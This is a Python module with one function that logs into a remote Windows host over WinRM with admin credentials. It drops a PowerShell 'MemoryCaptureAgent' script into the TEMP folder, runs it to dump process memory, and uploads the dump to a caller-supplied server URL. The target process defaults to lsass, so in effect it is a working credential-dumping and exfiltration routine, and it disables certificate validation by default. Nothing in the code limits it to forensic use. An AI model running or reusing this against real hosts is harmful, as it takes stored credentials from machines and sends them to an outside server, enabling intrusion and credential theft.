from __future__ import annotations

import base64
import os
from typing import Any, Dict, Optional

import winrm


def deploy_and_capture_winrm(
    host: str,
    username: str,
    password: str,
    server_upload_url: str,
    process_name: str = "lsass",
    use_https: bool = False,
    port: Optional[int] = None,
    transport: str = "ntlm",
    verify: bool = False,
    timeout_s: int = 3600,
) -> Dict[str, Any]:
    """
    Deploy MemoryCaptureAgent.ps1 to a remote Windows host via WinRM and execute it.

    - host: hostname or IP
    - username/password: credentials with admin privileges
    - server_upload_url: e.g. http://your-server:5000/upload
    - process_name: target process to dump (default 'lsass')
    - use_https: use https (port 5986) instead of http (5985)
    - port: override port if needed
    - transport: 'ntlm', 'credssp', or 'basic' (default 'ntlm')
    - verify: validate server certificate when use_https=True

    Returns dict with: ok, stdout, stderr, exit_status
    """

    endpoint_base = f"{'https' if use_https else 'http'}://{host}:{port or (5986 if use_https else 5985)}"

    # pywinrm's Session can accept base endpoint and appends '/wsman'
    session = winrm.Session(
        target=endpoint_base,
        auth=(username, password),
        transport=transport,
        server_cert_validation=("validate" if verify else "ignore"),
    )

    # Read agent and upload via base64 -> WriteAllBytes
    local_script_path = os.path.join(os.path.dirname(__file__), "MemoryCaptureAgent.ps1")
    with open(local_script_path, "rb") as fh:
        script_b64 = base64.b64encode(fh.read()).decode("ascii")

    ps_upload = f"""
    $p = Join-Path $env:TEMP 'MemoryCaptureAgent.ps1'
    $bytes = [Convert]::FromBase64String('{_ps_single(script_b64)}')
    [IO.File]::WriteAllBytes($p, $bytes)
    Write-Output $p
    """
    r1 = session.run_ps(ps_upload)
    if r1.status_code != 0:
        return {
            "ok": False,
            "stdout": r1.std_out.decode(errors="replace"),
            "stderr": r1.std_err.decode(errors="replace"),
            "exit_status": r1.status_code,
        }

    # Build and run agent command. Use -Insecure if HTTPS with self-signed (verify=False)
    insecure_switch = " -Insecure" if (use_https and not verify) else ""
    ps_run = (
        "$p = Join-Path $env:TEMP 'MemoryCaptureAgent.ps1'; "
        f"& $p -ServerURL '{_ps_single(server_upload_url)}' -UploadAfterCapture -ProcessName '{_ps_single(process_name)}'" + insecure_switch + " | Out-String"
    )

    r2 = session.run_ps(ps_run)
    return {
        "ok": r2.status_code == 0,
        "stdout": r2.std_out.decode(errors="replace"),
        "stderr": r2.std_err.decode(errors="replace"),
        "exit_status": r2.status_code,
    }


def _ps_single(value: str) -> str:
    """Escape single-quoted PowerShell string: wrap with ' and double inner '"""
    return value.replace("'", "''")
